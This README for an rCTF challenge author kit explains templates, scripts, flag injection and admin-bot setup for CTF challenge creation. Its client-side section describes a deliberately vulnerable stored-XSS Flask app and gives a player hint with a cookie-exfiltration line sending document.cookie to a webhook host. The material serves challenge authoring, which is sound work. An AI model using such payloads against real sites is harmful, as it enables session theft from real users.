# rCTF challenge author kit

This folder contains three Konata templates (`static`, `dynamic`, `client-side`)
and local scripts for creating challenges. It does not contain CI/CD configuration.

```text
challenges/
├── templates/
│   ├── static/
│   ├── dynamic/
│   └── client-side/
└── scripts/
    ├── new-challenge.sh
    ├── validate.py
    └── gen-port.py
```

## Requirements

- Python 3.12+
- `kona`
- PyYAML for validation:

  ```bash
  python3 -m pip install pyyaml
  ```

- An rCTF team token exported as `RCTF_TEAM_TOKEN` when syncing.

## Create a challenge

Run the generator from the repository root:

```bash
./scripts/new-challenge.sh static rev hello-rev
./scripts/new-challenge.sh dynamic web dummy-web
./scripts/new-challenge.sh client-side web guestbook-xss
```

The destination is `<category>/<slug>`. Use lowercase letters, digits, and
dashes for both values. `<kind>` is `static`, `dynamic`, or `client-side`.
The generator renames `*.template.yaml` and `*.template.ts` files (dropping
`.template`) and fills in `__CATEGORY__` and `__SLUG__` in `.yaml`, `.md`, `.py`,
and `.ts` files. Keep the slug unchanged after release because Konata
uses the path to identify the challenge.

## Static template

Use `static` for a challenge solved from downloadable files. The template
contains:

- `kona.yaml` with a shared static flag;
- `handout/` for player files;
- `solution/` for private author notes.

Only files listed under `attachments` are shipped to players. Never list
`solution/`, and never put the real flag in the handout.

The template contains `EDIT` and `KEEP` comments. `EDIT` marks values authors
normally change. `KEEP` marks structure required by Konata or the Docker
instancer; change it only when you understand the corresponding deployment
effect.

## Dynamic template

Use `dynamic` for anything that needs a live service. Each team receives a
container and a different flag. The Docker instancer injects:

```text
RCTF_FLAG
RCTF_FLAGS
```

The service must declare these variables in `instancerConfig.config.services`
and read `RCTF_FLAG` at runtime. Existing containers do not receive changes;
sync the challenge and start a new instance after edits.

The template is web-shaped by default:

- container port `8080`;
- endpoint kind `https`;
- host prefix from the challenge slug.

The dynamic template also contains `EDIT` and `KEEP` comments. Authors usually
edit the name, author, description, scoring, flag base, application files,
container port, endpoint kind, and endpoint title. Keep the dynamic flag
provider, `RCTF_FLAG` environment mapping, image-name alignment, and hardened
runtime settings.

For a TCP/TLS challenge such as the forensics quiz, change the service port and
endpoint together:

```yaml
expose:
  - "8998"
...
expose:
  - kind: tcp-ssl
    hostPrefix: __SLUG__
    containerName: app
    containerPort: 8998
    shouldDisplay: true
    title: TCP challenge
```

## Client-Side / Admin Bot Template

Use `client-side` for XSS/CSRF challenges where the rCTF Admin Bot visits a
player-submitted URL. It is the `dynamic` template plus:

- `adminBot: file: ./admin-bot.ts` in `kona.yaml`;
- `admin-bot.ts`, the bot script (generated from `admin-bot.template.ts`);
- `challenge/`, a deliberately vulnerable Flask app (stored XSS on the
  guestbook, flag behind `/admin/dashboard`).

```bash
./scripts/new-challenge.sh client-side web guestbook-xss
```

### Dynamic domains

rCTF instancer domains are randomized per team, so the bot must never hardcode
a host. Extract it from the URL the player submitted:

```ts
const domain = new URL(url).hostname;
```

Use that value as the cookie `domain`. The bot rejects non-HTTPS URLs because
the cookie is `secure` and would never be sent over plain HTTP.

### Opaque tokens

Never put the raw flag in the cookie. If you do, any player who steals the
cookie has the flag without ever reaching the intended protected functionality.
Set the cookie to `sha256(FLAG)` instead, and have the backend compare against
the same hash:

```ts
// admin-bot.ts
const token = await sha256Hex(flag);
```

```python
# server.py
ADMIN_TOKEN = hashlib.sha256(FLAG.encode()).hexdigest()
```

The stolen token is only useful when replayed against the challenge instance,
where the backend reveals the flag.

### Sandbox restrictions

> **Warning:** `node:*` modules are blocked in the admin bot sandbox.
> `import { createHash } from 'node:crypto'` will fail.

Use the Web Crypto API instead. The template ships a `sha256Hex` helper built on
`crypto.subtle.digest`. Bun's own `sleep` (`import { sleep } from 'bun'`) is
fine.

### CORS warning (player hint)

Players usually exfiltrate to a webhook such as
[webhook.site](https://webhook.site/). A plain cross-origin `fetch()` will often
fail there because of CORS, and players lose time debugging a working payload.
Add a hint to the challenge description telling players to exfiltrate with one
of:

- an `<img>` tag (`new Image().src = 'https://webhook/?c=' + document.cookie`);
- `navigator.sendBeacon(...)`;
- `fetch(..., {mode: 'no-cors'})`.

The template description already includes a short version of this hint; keep or
reword it.

### Validation checklist

Before syncing a `client-side` challenge, confirm:

- [ ] `httpOnly: false` is set on the bot's cookie if the intended solution is
      cookie theft (with `httpOnly: true`, `document.cookie` cannot read it).
- [ ] `secure: true` is set, and the endpoint `kind` is still `https`.
- [ ] The bot's hash logic matches the backend's: hex SHA-256 of the UTF-8 flag
      on both sides.
- [ ] The cookie `domain` comes from `new URL(url).hostname`, not a constant.
- [ ] `admin-bot.ts` uses no `node:*` imports.
- [ ] The cookie name (`session`) matches the one the backend reads.
- [ ] The description tells players how to exfiltrate (`<img>`, `sendBeacon`, or
      `no-cors` fetch) without revealing the solution.
- [ ] All `__REPLACE_ME__` values are replaced, and the image runs locally with
      `RCTF_FLAG` set.

## Validate and sync

From the repository root:

```bash
python3 scripts/validate.py
```

Before syncing, replace all `__REPLACE_ME__` values, add handout files, and
test a dynamic image locally. The validator checks YAML, flags, attachments,
Dockerfiles, dynamic flag delivery, and duplicate challenge identifiers.

## Generate an unused port

From the repository root, scan every `kona.yaml` and generate one port unused
by both the challenge manifests and the local host:

```bash
python3 scripts/gen-port.py
```

The script prints only a randomly selected port between `8000` and `65535`.

The check tests binding to `0.0.0.0`, so it detects ports already claimed by
host processes or Docker-published containers. Change the host mapping only;
keep the challenge's internal `containerPort` unchanged unless the service
itself listens on a different port.
